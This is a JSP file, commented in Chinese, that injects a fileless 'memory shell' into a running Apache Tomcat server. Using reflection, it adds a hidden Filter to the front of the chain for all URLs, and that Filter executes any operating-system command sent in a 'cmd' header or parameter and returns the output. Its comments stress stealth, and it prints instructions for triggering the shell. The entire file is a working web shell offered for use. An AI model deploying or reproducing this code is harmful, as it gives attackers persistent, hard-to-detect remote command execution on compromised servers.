<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.io.*" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="java.util.Map" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterDef" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterMap" %>
<%@ page import="org.apache.catalina.core.ApplicationFilterConfig" %>
<%@ page import="org.apache.catalina.Context" %>
<%!
    // ============ 恶意 Filter（最常用的内存马类型） ============
    public class MemFilter implements Filter {
        public void init(FilterConfig config) {}
        public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain)
                throws IOException, ServletException {
            HttpServletRequest hreq = (HttpServletRequest) req;
            // 触发条件：请求头带 X-Cmd，或参数带 cmd
            String cmd = hreq.getHeader("cmd");
            if (cmd == null) cmd = hreq.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuffer sb = new StringBuffer();
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                resp.getWriter().write("<pre>" + sb.toString() + "</pre>");
                return; // 拦截，不让请求继续
            }
            chain.doFilter(req, resp);
        }
        public void destroy() {}
    }
%>
<%
    // ============ Filter 型内存马注入 ============
    // 关键点：filterDefs + filterMaps + filterConfigs 三者缺一不可
    try {
        String filterName = "MemFilter";
        String urlPattern = "/*";   // 拦截所有请求，最隐蔽

        // 1. 获取 StandardContext
        ServletContext servletContext = request.getServletContext();
        Field appctxField = servletContext.getClass().getDeclaredField("context");
        appctxField.setAccessible(true);
        ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);
        Field stdctxField = applicationContext.getClass().getDeclaredField("context");
        stdctxField.setAccessible(true);
        StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);

        // 2. 先检查是否已注入，避免重复
        Field configsField = standardContext.getClass().getDeclaredField("filterConfigs");
        configsField.setAccessible(true);
        Map<String, ApplicationFilterConfig> filterConfigs =
            (Map<String, ApplicationFilterConfig>) configsField.get(standardContext);
        if (filterConfigs.get(filterName) != null) {
            out.print("⚠️ 已存在同名 Filter，跳过注入（" + filterName + "）");
            return;
        }

        // 3. 构造 FilterDef（过滤器定义）
        Filter filter = new MemFilter();
        FilterDef filterDef = new FilterDef();
        filterDef.setFilter(filter);
        filterDef.setFilterName(filterName);
        filterDef.setFilterClass(filter.getClass().getName());
        standardContext.addFilterDef(filterDef);

        // 4. 构造 FilterMap（URL 映射），放在最前面
        FilterMap filterMap = new FilterMap();
        filterMap.addURLPattern(urlPattern);
        filterMap.setFilterName(filterName);
        filterMap.setDispatcher(DispatcherType.REQUEST.name());
        standardContext.addFilterMapBefore(filterMap);  // 关键：before，放首位

        // 5. 构造 FilterConfig（通过反射，因为无公开 add 方法）
        java.lang.reflect.Constructor<ApplicationFilterConfig> ctor =
            ApplicationFilterConfig.class.getDeclaredConstructor(Context.class, FilterDef.class);
        ctor.setAccessible(true);
        ApplicationFilterConfig filterConfig = ctor.newInstance(standardContext, filterDef);
        filterConfigs.put(filterName, filterConfig);

        out.print("✅ Filter 内存马注入成功！<br>");
        out.print("触发方式：任意路径 + 请求头 <b>cmd: whoami</b> 或参数 ?cmd=whoami<br>");
        out.print("当前 filterMaps 数量: " + standardContext.findFilterMaps().length);
    } catch (Throwable t) {
        out.print("❌ 注入失败: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
